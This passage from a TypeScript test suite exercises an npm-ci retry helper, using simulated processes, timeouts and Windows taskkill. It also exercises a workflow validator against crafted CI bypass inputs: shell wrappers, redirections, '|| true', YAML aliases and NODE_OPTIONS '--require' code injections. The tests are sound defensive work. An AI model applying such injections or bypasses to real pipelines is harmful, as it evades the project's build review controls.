        if (listener === undefined) throw new Error("fake npm-ci child has no exit listener");
        listener(code, signal);
      }
    };
  };
  const createNpmCiClock = (autoStartCall: number) => {
    let nowNs = 0n;
    let timerCalls = 0;
    let nextTimerId = 0;
    const activeTimers = new Set<number>();
    return {
      nowNs: () => nowNs,
      setNowMs(ms: number) {
        nowNs = BigInt(ms) * 1_000_000n;
      },
      setTimeout(callback: () => void, ms: number) {
        timerCalls++;
        const timerId = ++nextTimerId;
        activeTimers.add(timerId);
        if (timerCalls >= autoStartCall) {
          queueMicrotask(() => {
            if (!activeTimers.delete(timerId)) return;
            nowNs += BigInt(ms) * 1_000_000n;
            callback();
          });
        }
        return timerId;
      },
      clearTimeout(timerId: number) {
        activeTimers.delete(timerId);
      }
    };
  };
  const fixedNpmCiSpec = () => ({
    command: process.execPath,
    args: ["/fixed/npm-cli.js", "ci", "--no-audit", "--no-fund"]
  });

  const beforeDeadlineClock = createNpmCiClock(Number.POSITIVE_INFINITY);
  const beforeDeadlineChild = createNpmCiChild(20_000);
  const beforeDeadlineTimerDurations: number[] = [];
  const beforeDeadlineExitZero = runNpmCiAttempt({
    platform: "linux",
    runtime: {
      processSpec: fixedNpmCiSpec,
      spawn: () => {
        queueMicrotask(() => {
          beforeDeadlineClock.setNowMs(59_999);
          beforeDeadlineChild.exit(0, null);
        });
        return beforeDeadlineChild.child;
      },
      setTimeout: (callback: () => void, ms: number) => {
        beforeDeadlineTimerDurations.push(ms);
        return beforeDeadlineClock.setTimeout(callback, ms);
      },
      clearTimeout: beforeDeadlineClock.clearTimeout,
      nowNs: beforeDeadlineClock.nowNs,
      kill: (_pid: number, signal: number | NodeJS.Signals) => {
        if (signal !== 0) failNpmCiControl("an already-empty process group must not be signalled");
        throw noSuchNpmCiProcess();
      },
      taskkill: () => failNpmCiControl("a Linux attempt must not invoke taskkill")
    }
  });
  await expect(beforeDeadlineExitZero).resolves.toMatchObject({ ok: true, timedOut: false, code: 0, signal: null });
  expect(beforeDeadlineTimerDurations).toEqual([60_000]);

  const lateClock = createNpmCiClock(Number.POSITIVE_INFINITY);
  const lateChild = createNpmCiChild(20_001);
  const lateExitZero = runNpmCiAttempt({
    platform: "linux",
    runtime: {
      processSpec: fixedNpmCiSpec,
      spawn: () => {
        queueMicrotask(() => {
          lateClock.setNowMs(60_000);
          lateChild.exit(0, null);
        });
        return lateChild.child;
      },
      setTimeout: lateClock.setTimeout,
      clearTimeout: lateClock.clearTimeout,
      nowNs: lateClock.nowNs,
      kill: (_pid: number, signal: number | NodeJS.Signals) => {
        if (signal !== 0) failNpmCiControl("an already-empty late process group must not be signalled");
        throw noSuchNpmCiProcess();
      },
      taskkill: () => failNpmCiControl("a Linux attempt must not invoke taskkill")
    }
  });
  await expect(lateExitZero).resolves.toMatchObject({ ok: false, timedOut: true, code: 0, signal: null });

  const timeoutClock = createNpmCiClock(1);
  const timeoutChild = createNpmCiChild(20_002);
  const timeoutSignals: NodeJS.Signals[] = [];
  let timeoutGroupAlive = true;
  const timedOutAttempt = runNpmCiAttempt({
    platform: "linux",
    runtime: {
      processSpec: fixedNpmCiSpec,
      spawn: () => timeoutChild.child,
      setTimeout: timeoutClock.setTimeout,
      clearTimeout: timeoutClock.clearTimeout,
      nowNs: timeoutClock.nowNs,
      kill: (_pid: number, signal: number | NodeJS.Signals) => {
        if (signal === 0) {
          if (timeoutGroupAlive) return true;
          throw noSuchNpmCiProcess();
        }
        if (typeof signal !== "string") throw new Error("unexpected numeric npm-ci signal");
        timeoutSignals.push(signal);
        if (signal === "SIGKILL") {
          timeoutGroupAlive = false;
          timeoutChild.exit(null, "SIGKILL");
        }
        return true;
      },
      taskkill: () => failNpmCiControl("a Linux attempt must not invoke taskkill")
    }
  });
  await expect(timedOutAttempt).resolves.toMatchObject({
    ok: false,
    timedOut: true,
    code: null,
    signal: "SIGKILL"
  });
  expect(timeoutSignals).toEqual(["SIGTERM", "SIGKILL"]);
  expect(timeoutGroupAlive).toBe(false);

  const survivingClock = createNpmCiClock(2);
  const survivingChild = createNpmCiChild(20_003);
  const survivingSignals: NodeJS.Signals[] = [];
  let survivingGroupAlive = true;
  let survivingAttemptCalls = 0;
  const survivingWaits: number[] = [];
  await expect(
    runNpmCiWithRetry({
      platform: "linux",
      attemptRunner: async () => {
        survivingAttemptCalls++;
        if (survivingAttemptCalls === 2) {
          expect(survivingGroupAlive).toBe(false);
          return { ok: true, timedOut: false, code: 0, signal: null, error: null };
        }
        return runNpmCiAttempt({
          platform: "linux",
          runtime: {
            processSpec: fixedNpmCiSpec,
            spawn: () => {
              queueMicrotask(() => {
                survivingClock.setNowMs(1_000);
                survivingChild.exit(0, null);
              });
              return survivingChild.child;
            },
            setTimeout: survivingClock.setTimeout,
            clearTimeout: survivingClock.clearTimeout,
            nowNs: survivingClock.nowNs,
            kill: (_pid: number, signal: number | NodeJS.Signals) => {
              if (signal === 0) {
                if (survivingGroupAlive) return true;
                throw noSuchNpmCiProcess();
              }
              if (typeof signal !== "string") throw new Error("unexpected numeric npm-ci signal");
              survivingSignals.push(signal);
              if (signal === "SIGKILL") survivingGroupAlive = false;
              return true;
            },
            taskkill: () => failNpmCiControl("a Linux attempt must not invoke taskkill")
          }
        });
      },
      wait: async (ms: number) => {
        survivingWaits.push(ms);
      },
      log: retryLog
    })
  ).resolves.toBe(2);
  expect(survivingAttemptCalls).toBe(2);
  expect(survivingWaits).toEqual([15_000]);
  expect(survivingSignals).toEqual(["SIGTERM", "SIGKILL"]);

  const persistentClock = createNpmCiClock(1);
  const persistentChild = createNpmCiChild(20_004);
  const persistentSignals: NodeJS.Signals[] = [];
  let persistentAttemptCalls = 0;
  const persistentWaits: number[] = [];
  await expect(
    runNpmCiWithRetry({
      platform: "linux",
      attemptRunner: async () => {
        persistentAttemptCalls++;
        return runNpmCiAttempt({
          platform: "linux",
          runtime: {
            processSpec: fixedNpmCiSpec,
            spawn: () => persistentChild.child,
            setTimeout: persistentClock.setTimeout,
            clearTimeout: persistentClock.clearTimeout,
            nowNs: persistentClock.nowNs,
            kill: (_pid: number, signal: number | NodeJS.Signals) => {
              if (signal === 0) return true;
              if (typeof signal !== "string") throw new Error("unexpected numeric npm-ci signal");
              persistentSignals.push(signal);
              if (signal === "SIGTERM") persistentChild.exit(null, "SIGTERM");
              return true;
            },
            taskkill: () => failNpmCiControl("a Linux attempt must not invoke taskkill")
          }
        });
      },
      wait: async (ms: number) => {
        persistentWaits.push(ms);
      },
      log: retryLog
    })
  ).rejects.toThrow(/POSIX process group did not disappear/u);
  expect(persistentAttemptCalls).toBe(1);
  expect(persistentWaits).toEqual([]);
  expect(persistentSignals).toEqual(["SIGTERM", "SIGKILL"]);

  const windowsClock = createNpmCiClock(1);
  const windowsChild = createNpmCiChild(20_005);
  const windowsTimerDurations: number[] = [];
  const taskkillCalls: Array<{ command: string; args: string[]; options: Record<string, unknown> }> = [];
  let windowsTimeoutAttempts = 0;
  const windowsTimeoutWaits: number[] = [];
  await expect(
    runNpmCiWithRetry({
      platform: "win32",
      attemptRunner: async () => {
        windowsTimeoutAttempts++;
        return runNpmCiAttempt({
          platform: "win32",
          runtime: {
            processSpec: fixedNpmCiSpec,
            spawn: () => windowsChild.child,
            spawnSync: (command: string, args: string[], options: Record<string, unknown>) => {
              taskkillCalls.push({ command, args, options });
              if (taskkillCalls.length === 1) return { status: 1, signal: null };
              windowsChild.exit(null, "SIGKILL");
              return { status: 0, signal: null };
            },
            setTimeout: (callback: () => void, ms: number) => {
              windowsTimerDurations.push(ms);
              return windowsClock.setTimeout(callback, ms);
            },
            clearTimeout: windowsClock.clearTimeout,
            nowNs: windowsClock.nowNs,
            kill: () => failNpmCiControl("a Windows attempt must not signal a POSIX group")
          }
        });
      },
      wait: async (ms: number) => {
        windowsTimeoutWaits.push(ms);
      },
      log: retryLog
    })
  ).rejects.toThrow(/Windows timeout is terminal because taskkill cannot prove all descendants/u);
  expect(windowsTimeoutAttempts).toBe(1);
  expect(windowsTimeoutWaits).toEqual([]);
  expect(windowsTimerDurations).toEqual([180_000]);
  expect(taskkillCalls.map(({ command }) => command)).toEqual([
    "C:\\Windows\\System32\\taskkill.exe",
    "C:\\Windows\\System32\\taskkill.exe"
  ]);
  expect(taskkillCalls.map(({ args }) => args)).toEqual([
    ["/PID", "20005", "/T"],
    ["/PID", "20005", "/T", "/F"]
  ]);
  expect(taskkillCalls[0]?.options).toMatchObject({ shell: false, timeout: 8_000, windowsHide: true });
  expect(taskkillCalls[1]?.options).toMatchObject({ shell: false, timeout: 10_000, windowsHide: true });

  let windowsSuccessAttempts = 0;
  await expect(
    runNpmCiWithRetry({
      platform: "win32",
      attemptRunner: async (attemptOptions: { platform?: NodeJS.Platform }) => {
        expect(attemptOptions.platform).toBe("win32");
        windowsSuccessAttempts++;
        return { ok: true, timedOut: false, code: 0, signal: null, error: null };
      },
      wait: async () => failNpmCiControl("a successful Windows install must not wait for a retry"),
      log: retryLog
    })
  ).resolves.toBe(1);
  expect(windowsSuccessAttempts).toBe(1);

  let defaultAttemptPlatform: NodeJS.Platform | undefined;
  await expect(
    runNpmCiWithRetry({
      attemptRunner: async (attemptOptions: { platform?: NodeJS.Platform }) => {
        defaultAttemptPlatform = attemptOptions.platform;
        return { ok: true, timedOut: false, code: 0, signal: null, error: null };
      },
      wait: async () => failNpmCiControl("a successful default-platform install must not wait for a retry"),
      log: retryLog
    })
  ).resolves.toBe(1);
  expect(defaultAttemptPlatform).toBe(process.platform);

  const windowsExitChild = createNpmCiChild(20_050);
  let windowsExitAttempts = 0;
  const windowsExitWaits: number[] = [];
  await expect(
    runNpmCiWithRetry({
      platform: "win32",
      attemptRunner: async () => {
        windowsExitAttempts++;
        return runNpmCiAttempt({
          platform: "win32",
          runtime: {
            processSpec: fixedNpmCiSpec,
            spawn: () => {
              queueMicrotask(() => windowsExitChild.exit(1, null));
              return windowsExitChild.child;
            },
            setTimeout: () => 1,
            clearTimeout: () => {},
            taskkill: () => failNpmCiControl("an ordinary Windows exit must not invoke taskkill")
          }
        });
      },
      wait: async (ms: number) => {
        windowsExitWaits.push(ms);
      },
      log: retryLog
    })
  ).rejects.toThrow(/failed after 1 attempt \(exit=1 signal=null\)/u);
  expect(windowsExitAttempts).toBe(1);
  expect(windowsExitWaits).toEqual([]);

  const failedTaskkillClock = createNpmCiClock(1);
  const failedTaskkillChild = createNpmCiChild(20_006);
  const failedTaskkillModes: boolean[] = [];
  let failedTaskkillAttempts = 0;
  const failedTaskkillWaits: number[] = [];
  await expect(
    runNpmCiWithRetry({
      platform: "win32",
      attemptRunner: async () => {
        failedTaskkillAttempts++;
        return runNpmCiAttempt({
          platform: "win32",
          runtime: {
            processSpec: fixedNpmCiSpec,
            spawn: () => failedTaskkillChild.child,
            setTimeout: failedTaskkillClock.setTimeout,
            clearTimeout: failedTaskkillClock.clearTimeout,
            nowNs: failedTaskkillClock.nowNs,
            kill: () => failNpmCiControl("a Windows attempt must not signal a POSIX group"),
            taskkill: (_pid: number, force: boolean, timeoutMs: number) => {
              expect(timeoutMs).toBeGreaterThan(0);
              failedTaskkillModes.push(force);
              throw new Error("taskkill unavailable");
            }
          }
        });
      },
      wait: async (ms: number) => {
        failedTaskkillWaits.push(ms);
      },
      log: retryLog
    })
  ).rejects.toThrow(/Windows taskkill \/T \/F did not complete/u);
  expect(failedTaskkillAttempts).toBe(1);
  expect(failedTaskkillWaits).toEqual([]);
  expect(failedTaskkillModes).toEqual([false, true]);

  const cancellationReason = (signal: "SIGINT" | "SIGTERM") => {
    const reason = new Error(`cancelled by ${signal}`);
    Object.defineProperty(reason, "forwardSignal", { value: signal, enumerable: true });
    return reason;
  };
  const raceClock = createNpmCiClock(2);
  const raceChild = createNpmCiChild(20_007);
  const raceController = new AbortController();
  const raceReason = cancellationReason("SIGINT");
  const raceSignals: NodeJS.Signals[] = [];
  let raceGroupAlive = true;
  const exitAbortRace = runNpmCiAttempt({
    signal: raceController.signal,
    platform: "linux",
    runtime: {
      processSpec: fixedNpmCiSpec,
      spawn: () => {
        queueMicrotask(() => {
          raceChild.exit(0, null);
          raceController.abort(raceReason);
        });
        return raceChild.child;
      },
      setTimeout: raceClock.setTimeout,
      clearTimeout: raceClock.clearTimeout,
      nowNs: raceClock.nowNs,
      kill: (_pid: number, signal: number | NodeJS.Signals) => {
        if (signal === 0) {
          if (raceGroupAlive) return true;
          throw noSuchNpmCiProcess();
        }
        if (typeof signal !== "string") throw new Error("unexpected numeric npm-ci signal");
        raceSignals.push(signal);
        raceGroupAlive = false;
        return true;
      },
      taskkill: () => failNpmCiControl("a Linux attempt must not invoke taskkill")
    }
  });
  await expect(exitAbortRace).rejects.toBe(raceReason);
  expect(raceSignals).toEqual(["SIGINT"]);

  const termClock = createNpmCiClock(2);
  const termChild = createNpmCiChild(20_008);
  const termController = new AbortController();
  const termReason = cancellationReason("SIGTERM");
  const termSignals: NodeJS.Signals[] = [];
  let termGroupAlive = true;
  const termAbort = runNpmCiAttempt({
    signal: termController.signal,
    platform: "linux",
    runtime: {
      processSpec: fixedNpmCiSpec,
      spawn: () => termChild.child,
      setTimeout: termClock.setTimeout,
      clearTimeout: termClock.clearTimeout,
      nowNs: termClock.nowNs,
      kill: (_pid: number, signal: number | NodeJS.Signals) => {
        if (signal === 0) {
          if (termGroupAlive) return true;
          throw noSuchNpmCiProcess();
        }
        if (typeof signal !== "string") throw new Error("unexpected numeric npm-ci signal");
        termSignals.push(signal);
        termGroupAlive = false;
        termChild.exit(null, signal);
        return true;
      },
      taskkill: () => failNpmCiControl("a Linux attempt must not invoke taskkill")
    }
  });
  termController.abort(termReason);
  await expect(termAbort).rejects.toBe(termReason);
  expect(termSignals).toEqual(["SIGTERM"]);

  const lateCancelClock = createNpmCiClock(1);
  const lateCancelChild = createNpmCiChild(20_009);
  const lateCancelController = new AbortController();
  const lateCancelReason = cancellationReason("SIGINT");
  const lateCancelSignals: NodeJS.Signals[] = [];
  let lateCancelGroupAlive = true;
  let lateCancelAttemptCalls = 0;
  const lateCancelWaits: number[] = [];
  await expect(
    runNpmCiWithRetry({
      signal: lateCancelController.signal,
      platform: "linux",
      attemptRunner: async () => {
        lateCancelAttemptCalls++;
        return runNpmCiAttempt({
          signal: lateCancelController.signal,
          platform: "linux",
          runtime: {
            processSpec: fixedNpmCiSpec,
            spawn: () => lateCancelChild.child,
            setTimeout: lateCancelClock.setTimeout,
            clearTimeout: lateCancelClock.clearTimeout,
            nowNs: lateCancelClock.nowNs,
            kill: (pid: number, signal: number | NodeJS.Signals) => {
              expect(pid).toBe(-20_009);
              if (signal === 0) {
                if (lateCancelGroupAlive) return true;
                throw noSuchNpmCiProcess();
              }
              if (typeof signal !== "string") throw new Error("unexpected numeric npm-ci signal");
              lateCancelSignals.push(signal);
              if (signal === "SIGTERM") queueMicrotask(() => lateCancelController.abort(lateCancelReason));
              if (signal === "SIGKILL") {
                lateCancelGroupAlive = false;
                lateCancelChild.exit(null, "SIGKILL");
              }
              return true;
            },
            taskkill: () => failNpmCiControl("a Linux attempt must not invoke taskkill")
          }
        });
      },
      wait: async (ms: number) => {
        lateCancelWaits.push(ms);
      },
      log: retryLog
    })
  ).rejects.toBe(lateCancelReason);
  expect(lateCancelAttemptCalls).toBe(1);
  expect(lateCancelWaits).toEqual([]);
  expect(lateCancelSignals).toEqual(["SIGTERM", "SIGINT", "SIGKILL"]);

  const latchController = new AbortController();
  const latchReason = cancellationReason("SIGTERM");
  let latchAttemptCalls = 0;
  const latchWaits: number[] = [];
  await expect(
    runNpmCiWithRetry({
      signal: latchController.signal,
      platform: "linux",
      attemptRunner: async () => {
        latchAttemptCalls++;
        latchController.abort(latchReason);
        return { ok: true, timedOut: false, code: 0, signal: null, error: null };
      },
      wait: async (ms: number) => {
        latchWaits.push(ms);
      },
      log: retryLog
    })
  ).rejects.toBe(latchReason);
  expect(latchAttemptCalls).toBe(1);
  expect(latchWaits).toEqual([]);

  expect(npmCiWorkflowProblems(workflowSources)).toEqual([]);
  const ciWorkflowSource = workflowSources.get("ci.yml");
  if (ciWorkflowSource === undefined) throw new Error("missing ci.yml workflow source");
  const receiptCarrier = /^ {10}expected_manifest_sha=([0-9a-f]{64})$/mu.exec(ciWorkflowSource)?.[0];
  if (receiptCarrier === undefined) throw new Error("missing lint receipt carrier");
  const replacementDigest = receiptCarrier.endsWith("f".repeat(64)) ? "e".repeat(64) : "f".repeat(64);
  const rekeyedReceiptCarrier = `          expected_manifest_sha=${replacementDigest}`;
  expect(
    npmCiWorkflowProblems(
      new Map(workflowSources).set("ci.yml", mutateSourceOnce(ciWorkflowSource, receiptCarrier, rekeyedReceiptCarrier))
    )
  ).toEqual([]);
  for (const invalidReceiptCarrier of [
    "          expected_manifest_sha=missing",
    `${receiptCarrier}\n${receiptCarrier}`
  ]) {
    expect(
      npmCiWorkflowProblems(
        new Map(workflowSources).set(
          "ci.yml",
          mutateSourceOnce(ciWorkflowSource, receiptCarrier, invalidReceiptCarrier)
        )
      )
    ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ci.yml#lint`);
  }
  for (const [jobId, staleTimeout] of [
    ["test", 10],
    ["test-macos", 15]
  ] as const) {
    expect(
      npmCiWorkflowProblems(
        mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
          mutableNpmCiJob(document, jobId)["timeout-minutes"] = staleTimeout;
        })
      )
    ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ci.yml#${jobId}`);
  }
  // The npm-free release keeps exactly two jobs, so only `github_release` carries the split handoff
  // downloader; a retired `npm_publish` / `mcp_registry` job would make `mutableNpmCiJob` throw.
  for (const jobId of ["github_release"] as const) {
    expect(
      npmCiWorkflowProblems(
        mutateNpmCiWorkflow(workflowSources, "release.yml", (document) => {
          const downloader = yamlSteps(mutableNpmCiJob(document, jobId)).find(
            (step) => step.name === "Download and verify exact release handoff"
          );
          if (downloader === undefined || typeof downloader.run !== "string") {
            throw new Error(`missing split handoff downloader for ${jobId}`);
          }
          downloader.run += "\ntrue";
        })
      )
    ).toEqual([`${NPM_CI_WORKFLOW_PROBLEM}: literal npm command inventory drifted in release.yml#${jobId}`]);
  }
  expectProblemFragments(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        mutableNpmCiInstallStep(mutableNpmCiJob(document, "lint")).run = "true";
      })
    ),
    ["invalid ci.yml#lint", "found 15"]
  );
  expectProblemFragments(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        mutableNpmCiInstallStep(mutableNpmCiJob(document, "lint")).run = "npm ci";
      })
    ),
    ["literal npm command inventory drifted in ci.yml#lint", "invalid ci.yml#lint"]
  );
  expectProblemFragments(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        mutableNpmCiInstallStep(mutableNpmCiJob(document, "lint")).run = "env CI=true npm ci";
      })
    ),
    ["literal npm command inventory drifted in ci.yml#lint", "invalid ci.yml#lint"]
  );
  const yamlAliasBypass = new Map(workflowSources).set(
    "npm-ci-bypass.yaml",
    "name: npm-ci-bypass\n" +
      "on: workflow_dispatch\n" +
      "x-install: &install npm.cmd ci\n" +
      "jobs:\n" +
      "  bypass:\n" +
      "    runs-on: windows-2025\n" +
      "    timeout-minutes: 10\n" +
      "    steps:\n" +
      "      - { name: Alias install, run: *install }\n" +
      "  bypass-exe:\n" +
      "    runs-on: windows-2025\n" +
      "    timeout-minutes: 10\n" +
      "    steps:\n" +
      "      - { name: Executable install, run: NPM.EXE ci }\n" +
      "  bypass-quoted:\n" +
      "    runs-on: ubuntu-latest\n" +
      "    timeout-minutes: 10\n" +
      "    steps:\n" +
      "      - { name: Quoted install, run: '\"npm\" ci' }\n" +
      "  bypass-shell-wrapper:\n" +
      "    runs-on: ubuntu-latest\n" +
      "    timeout-minutes: 10\n" +
      "    steps:\n" +
      "      - { name: Shell wrapped install, run: 'bash -c \"npm ci\"' }\n" +
      "  bypass-redirection:\n" +
      "    runs-on: ubuntu-latest\n" +
      "    timeout-minutes: 10\n" +
      "    steps:\n" +
      "      - { name: Redirected install, run: 'npm ci>install.log' }\n" +
      "  bypass-middle-redirection:\n" +
      "    runs-on: ubuntu-latest\n" +
      "    timeout-minutes: 10\n" +
      "    steps:\n" +
      "      - { name: Mid-command redirection, run: 'npm>install.log ci' }\n" +
      "  bypass-quoted-subcommand:\n" +
      "    runs-on: ubuntu-latest\n" +
      "    timeout-minutes: 10\n" +
      "    steps:\n" +
      "      - { name: Quoted subcommand, run: 'npm \"ci\"' }\n" +
      "  bypass-bash-continuation:\n" +
      "    runs-on: ubuntu-latest\n" +
      "    timeout-minutes: 10\n" +
      "    steps:\n" +
      "      - name: Continued Bash install\n" +
      "        run: |\n" +
      "          npm \\\n" +
      "            ci\n" +
      "  bypass-powershell-continuation:\n" +
      "    runs-on: windows-2025\n" +
      "    timeout-minutes: 10\n" +
      "    steps:\n" +
      "      - name: Continued PowerShell install\n" +
      "        run: |\n" +
      "          npm `\n" +
      "            ci\n"
  );
  expect(npmCiWorkflowProblems(yamlAliasBypass)).toContain(
    `${NPM_CI_WORKFLOW_PROBLEM}: literal npm command inventory drifted in npm-ci-bypass.yaml#bypass`
  );
  expect(npmCiWorkflowProblems(yamlAliasBypass)).toContain(
    `${NPM_CI_WORKFLOW_PROBLEM}: literal npm command inventory drifted in npm-ci-bypass.yaml#bypass-exe`
  );
  expect(npmCiWorkflowProblems(yamlAliasBypass)).toContain(
    `${NPM_CI_WORKFLOW_PROBLEM}: literal npm command inventory drifted in npm-ci-bypass.yaml#bypass-quoted`
  );
  expect(npmCiWorkflowProblems(yamlAliasBypass)).toContain(
    `${NPM_CI_WORKFLOW_PROBLEM}: literal npm command inventory drifted in npm-ci-bypass.yaml#bypass-shell-wrapper`
  );
  expect(npmCiWorkflowProblems(yamlAliasBypass)).toContain(
    `${NPM_CI_WORKFLOW_PROBLEM}: literal npm command inventory drifted in npm-ci-bypass.yaml#bypass-redirection`
  );
  expect(npmCiWorkflowProblems(yamlAliasBypass)).toContain(
    `${NPM_CI_WORKFLOW_PROBLEM}: literal npm command inventory drifted in npm-ci-bypass.yaml#bypass-middle-redirection`
  );
  expect(npmCiWorkflowProblems(yamlAliasBypass)).toContain(
    `${NPM_CI_WORKFLOW_PROBLEM}: literal npm command inventory drifted in npm-ci-bypass.yaml#bypass-quoted-subcommand`
  );
  expect(npmCiWorkflowProblems(yamlAliasBypass)).toContain(
    `${NPM_CI_WORKFLOW_PROBLEM}: literal npm command inventory drifted in npm-ci-bypass.yaml#bypass-bash-continuation`
  );
  expect(npmCiWorkflowProblems(yamlAliasBypass)).toContain(
    `${NPM_CI_WORKFLOW_PROBLEM}: literal npm command inventory drifted in npm-ci-bypass.yaml#bypass-powershell-continuation`
  );
  const plainNewlineCommand = new Map(workflowSources).set(
    "npm-ci-plain-newline.yaml",
    "name: npm-ci-plain-newline\n" +
      "on: workflow_dispatch\n" +
      "jobs:\n" +
      "  plain:\n" +
      "    runs-on: ubuntu-latest\n" +
      "    timeout-minutes: 10\n" +
      "    steps:\n" +
      "      - name: Separate commands\n" +
      "        run: |\n" +
      "          npm\n" +
      "          ci\n"
  );
  expect(npmCiWorkflowProblems(plainNewlineCommand)).toContain(
    `${NPM_CI_WORKFLOW_PROBLEM}: literal npm command inventory drifted in npm-ci-plain-newline.yaml#plain`
  );
  for (const command of [
    "npm clean-install",
    "npm ic",
    "npm install-clean",
    "npm isntall-clean",
    "@npm.cmd ci",
    "npm.ps1 ci",
    "npm 2>&1 ci",
    "node scripts//NPM-CI-WITH-RETRY.mjs",
    "echo npm ci",
    "npm run ci"
  ]) {
    expect(
      npmCiWorkflowProblems(
        mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
          const steps = mutableNpmCiJob(document, "lint").steps;
          if (!Array.isArray(steps)) throw new Error("literal npm inventory mutation requires steps");
          steps.push({ name: "Unreviewed npm-bearing command", run: command });
        })
      ),
      command
    ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: literal npm command inventory drifted in ci.yml#lint`);
  }
  expectProblemFragments(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        mutableNpmCiInstallStep(mutableNpmCiJob(document, "lint")).run = "node scripts/npm-ci-with-retry.mjs || true";
      })
    ),
    ["noncanonical helper in ci.yml#lint", "invalid ci.yml#lint", "expected 16 helpers, found 15"]
  );
  expectProblemFragments(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        const lint = mutableNpmCiJob(document, "lint");
        const steps = lint.steps;
        if (!Array.isArray(steps)) throw new Error("lint mutation requires steps");
        const installIndex = steps.findIndex((step) => yamlRecord(step)?.run === NPM_CI_HELPER_COMMAND);
        if (installIndex < 0) throw new Error("lint mutation requires install");
        steps.splice(installIndex + 1, 0, JSON.parse(JSON.stringify(steps[installIndex])));
      })
    ),
    ["invalid ci.yml#lint", "found 17"]
  );
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        mutableNpmCiInstallStep(mutableNpmCiJob(document, "lint"))["continue-on-error"] = true;
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ci.yml#lint`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        const lint = mutableNpmCiJob(document, "lint");
        const steps = lint.steps;
        if (!Array.isArray(steps)) throw new Error("lint mutation requires steps");
        const setupIndex = steps.findIndex(
          (step) =>
            typeof yamlRecord(step)?.uses === "string" &&
            String(yamlRecord(step)?.uses).startsWith("actions/setup-node@")
        );
        const installIndex = steps.findIndex((step) => yamlRecord(step)?.run === NPM_CI_HELPER_COMMAND);
        if (setupIndex < 0 || installIndex < 0) throw new Error("lint mutation requires setup and install");
        [steps[setupIndex], steps[installIndex]] = [steps[installIndex], steps[setupIndex]];
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ci.yml#lint`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        mutableNpmCiJob(document, "lint")["runs-on"] = "self-hosted";
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ci.yml#lint`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        mutableNpmCiJob(document, "oia")["timeout-minutes"] = 9;
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ci.yml#oia`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        mutableNpmCiJob(document, "lint")["continue-on-error"] = true;
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ci.yml#lint`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        mutableNpmCiJob(document, "lint").if = `\${{ false }}`;
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ci.yml#lint`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        mutableNpmCiJob(document, "lint").defaults = { run: { shell: "bash -e {0}" } };
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ci.yml#lint`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        mutableNpmCiJob(document, "lint").env = { NODE_OPTIONS: "--require ./bypass.cjs" };
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ci.yml#lint`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        mutableNpmCiJob(document, "lint").container = "node:22";
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ci.yml#lint`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        mutableNpmCiJob(document, "lint").services = { npm: { image: "node:22" } };
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ci.yml#lint`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        document.defaults = { run: { shell: "bash -e {0}" } };
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: workflow boundary drifted in ci.yml`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        document.env = { NODE_OPTIONS: "--require ./workflow-bypass.cjs" };
      })
    )
  ).toContain(`${NPM_CI_WORKFLOW_PROBLEM}: workflow boundary drifted in ci.yml`);
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "ci.yml", (document) => {
        const auditStep = yamlSteps(mutableNpmCiJob(document, "audit")).find(
          (step) => step.run === NPM_CI_AUDIT_COMMAND
        );
        if (auditStep === undefined) throw new Error("audit mutation requires bounded command");
        auditStep.run = "npm run check:audit";
      })
    )
  ).toEqual(
    expect.arrayContaining([
      `${NPM_CI_WORKFLOW_PROBLEM}: unbounded check:audit in ci.yml#audit`,
      `${NPM_CI_WORKFLOW_PROBLEM}: invalid bounded audit in ci.yml#audit`,
      `${NPM_CI_WORKFLOW_PROBLEM}: expected 2 bounded audits, found 1`
    ])
  );
  expect(
    npmCiWorkflowProblems(
      mutateNpmCiWorkflow(workflowSources, "release.yml", (document) => {
